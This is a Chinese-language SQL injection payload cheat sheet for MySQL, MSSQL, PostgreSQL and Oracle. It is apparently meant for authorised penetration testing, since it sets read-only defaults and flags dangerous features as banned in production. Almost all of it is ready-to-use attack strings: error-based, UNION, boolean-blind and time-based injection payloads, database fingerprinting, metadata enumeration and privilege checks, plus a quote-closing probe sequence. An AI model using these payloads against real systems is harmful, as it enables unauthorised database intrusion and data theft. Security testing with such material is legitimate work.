# 四大 DBMS payload 速查

用法：先按错误文本/语法指纹定 DBMS，再查对应节。所有 payload 默认只读、延迟 ≤3s、提取 LIMIT 1。生产禁用项已标注。

## 指纹速判（错误文本特征）

| 错误文本片段 | DBMS |
|---|---|
| `You have an error in your SQL syntax` | MySQL/MariaDB |
| `Unclosed quotation mark after the character string` | MSSQL |
| `unterminated quoted string` / `syntax error at or near` | PostgreSQL |
| `ORA-01756` / `ORA-00933` / `quoted string not properly terminated` | Oracle |
| `SQLite3::SQLException` / `unrecognized token` | SQLite（补充） |

无报错时的语法探测：`||` 连接（PG/Oracle）、`CONCAT`（MySQL）、`+` 连接（MSSQL）、`FROM dual` 是否必需（Oracle）。

## MySQL / MariaDB

- 注释：`-- -`（`--` 后必须跟空格）、`#`、`/*...*/`、版本内联 `/*!50000 UNION*/`
- 指纹：`version()`、`@@version`、`database()`、`user()`、`current_user()`
- 字符串连接：`CONCAT(a,b)`、`CONCAT_WS(0x3a,a,b)`；字符串可用十六进制 `0x616263` 免引号
- 布尔：`AND 1=1` / `AND 1=2`；`AND` 可换 `&&`，`OR` 可换 `||`（默认 sql_mode）
- UNION：`UNION SELECT NULL,NULL,...`；原查询置空用 `id=-1` 或 `AND 1=2`
- 报错：
  - `AND extractvalue(1,concat(0x7e,version()))`
  - `AND updatexml(1,concat(0x7e,version()),1)`
  - 老版本（≤5.5）floor/rand group by 报错（重查询，生产慎用）
- 布尔盲注：`AND ASCII(SUBSTR((SELECT database()),1,1))>109`（二分）；`LENGTH()` 取长度
- 时间：`AND SLEEP(3)`；条件 `AND IF(1=1,SLEEP(3),0)`
  - 生产禁用：`BENCHMARK(10000000,MD5(1))` 大循环
- 元数据：`SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1`；列名查 `information_schema.columns`（table_name 用 0x 十六进制免引号）
- 行数限制：`LIMIT 0,1`
- 权限检查：当前用户 FILE 权限（`mysql.user` 读不到就只报告当前用户）
- 生产禁用：`load_file()`、`INTO OUTFILE/DUMPFILE`、UDF 提权

## MSSQL

- 注释：`--`（无需尾随空格）、`/*...*/`
- 指纹：`@@version`、`SERVERPROPERTY('productversion')`、`DB_NAME()`、`SYSTEM_USER`、`CURRENT_USER`
- 字符串连接：`+`；`CONCAT`（2012+）
- 堆叠：天然支持 `;` 分隔（生产只读验证，不测写）
- UNION：`UNION SELECT NULL,NULL,...`；类型不匹配时用 `CAST` 调整
- 报错：`AND 1=CAST(@@version AS INT)`、`AND 1=CONVERT(INT,DB_NAME())`
- 布尔盲注：`AND ASCII(SUBSTRING((SELECT DB_NAME()),1,1))>100`；`LEN()` 取长度
- 时间：`; IF (1=1) WAITFOR DELAY '0:0:3'--`（堆叠）；无堆叠时用条件重查询替代（慎用，控制成本）
- 元数据：`SELECT TOP 1 name FROM sysobjects WHERE xtype='U'`；`sys.tables`/`sys.columns`；`information_schema.tables` 同样可用
- 行数限制：`TOP 1`、`OFFSET 0 ROWS FETCH NEXT 1 ROWS ONLY`（2012+）
- 权限检查：`SELECT IS_SRVROLEMEMBER('sysadmin')`
- 生产禁用：`xp_cmdshell`、`OPENROWSET`、`sp_OACreate`；OOB `xp_dirtree` 需单独确认

## PostgreSQL

- 注释：`--`、`/*...*/`
- 指纹：`version()`、`current_database()`、`current_user`、`session_user`
- 字符串连接：`||`；`CHR()` 免引号
- 堆叠：多数驱动支持 `;`
- UNION：`UNION SELECT NULL,NULL,...`；类型严格，用 `::text` 转换
- 报错：`AND 1=CAST(version() AS INT)`、`AND 1=CAST(current_database() AS NUMERIC)`
- 布尔盲注：`AND ASCII(SUBSTR((SELECT current_database()),1,1))>100`
- 时间：`AND 1=(SELECT CASE WHEN (1=1) THEN (SELECT 1 FROM pg_sleep(3)) ELSE 1 END)`；或堆叠 `; SELECT pg_sleep(3)--`
  - 注意 `pg_sleep` 返回 void，不能直接放比较表达式，用子查询包装
- 元数据：`SELECT table_name FROM information_schema.tables WHERE table_schema='public' LIMIT 1`；`pg_catalog.pg_tables`
- 行数限制：`LIMIT 1 OFFSET 0`
- 权限检查：`SELECT usesuper FROM pg_user WHERE usename=current_user`
- 生产禁用：`COPY ... TO PROGRAM`、`pg_read_file`、大对象写文件

## Oracle

- 注释：`--`、`/*...*/`
- 特点：SELECT 必须 `FROM`（用 `dual`）；无 LIMIT，用 `ROWNUM=1` 或 `FETCH FIRST 1 ROWS ONLY`（12c+）；空字符串=NULL
- 指纹：`(SELECT banner FROM v$version WHERE ROWNUM=1)`、`(SELECT user FROM dual)`、`SYS_CONTEXT('USERENV','CURRENT_USER')`、`(SELECT name FROM v$database)`
- 字符串连接：`||`；`CONCAT(a,b)` 仅两参
- UNION：`UNION SELECT NULL,NULL,... FROM dual`；列类型严格
- 报错：
  - `AND 1=CTXSYS.DRITHSX.SN(1,(SELECT user FROM dual))`
  - `AND 1=UTL_INADDR.GET_HOST_ADDRESS((SELECT banner FROM v$version WHERE ROWNUM=1))`（会触发 DNS 解析，注意 OOB 红线，默认不用）
  - 类型转换错误（`TO_NUMBER` 等）
- 布尔盲注：`AND ASCII(SUBSTR((SELECT user FROM dual),1,1))>65`
- 时间：`AND 1=DBMS_LOCK.SLEEP(3)`（需 EXECUTE 权限）；无权限时用重查询替代（控制成本）；`UTL_INADDR` 解析延迟属 OOB，需单独确认
- 元数据：`SELECT table_name FROM all_tables WHERE ROWNUM=1`；`user_tables`（当前用户）、`all_tab_columns`
- 权限检查：`SELECT granted_role FROM user_role_privs`
- 生产禁用：`UTL_FILE` 写文件、Java 存储过程执行命令

## 通用技巧

- 闭合探测序列：`'` → `''`（恢复？）→ `' -- -` → `') -- -` → `" -- -` → `')) -- -`
- 数字型优先用算术等价（`2-1`）确认，比引号更干净
- 指纹提取优先级：version → 当前用户 → 当前库 → 一个表名
- 所有子查询提取加行数限制；报错通道一次只带一个字段（错误文本长度有限：MySQL extractvalue 约 32 字符，用 SUBSTR 分段）
- 时间判定：同一 payload 采样 3 次 + 一次"条件假不睡"对照，排除网络抖动
